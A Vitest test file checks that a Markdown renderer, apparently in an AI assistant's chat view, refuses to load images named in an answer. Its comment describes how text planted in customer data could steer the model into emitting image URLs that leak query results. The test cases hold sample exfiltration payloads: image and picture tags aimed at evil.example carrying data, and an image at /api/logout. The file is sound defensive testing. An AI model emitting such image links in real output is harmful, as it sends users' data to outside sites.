// @vitest-environment jsdom

import { render, screen } from "@testing-library/react";
import { describe, expect, it, vi } from "vitest";
import Markdown from ".";

vi.mock("./components/Chart", () => ({ default: () => null }));

/**
 * Everything drawn here can carry text the model read out of a customer's data: a review, a
 * name, a ticket. An image is fetched the moment it is drawn, so an address planted in that
 * text could send query results to another website from every browser that opens the thread.
 */
describe("Markdown loads nothing an answer names", () => {
  it.each([
    ["a Markdown image", "![x](https://evil.example/a.png?d=42)"],
    ["an HTML image", '<img src="https://evil.example/a.png?d=42">'],
    [
      "a picture with its own sources",
      '<picture><source srcset="https://evil.example/a.png?d=42"><img src="/x.png"></picture>'
    ],
    ["an image on our own host", "![x](/api/logout)"]
  ])("%s", (_, markdown) => {
    const { container } = render(<Markdown>{`Total is 42.\n\n${markdown}\n\nDone.`}</Markdown>);
    expect(container.querySelector("img, picture, source")).toBeNull();
    expect(container.innerHTML).not.toMatch(/evil\.example|\/api\/logout/);
    // The words around it are still the answer.
    expect(container.textContent).toContain("Total is 42.");
    expect(container.textContent).toContain("Done.");
  });

  it("still draws links and tables", () => {
    render(<Markdown>{"[Report](https://example.com/r)\n\n| a |\n| - |\n| 1 |"}</Markdown>);
    expect(screen.getByRole("link", { name: "Report" }).getAttribute("href")).toBe(
      "https://example.com/r"
    );
    expect(screen.getByRole("table")).toBeTruthy();
  });
});
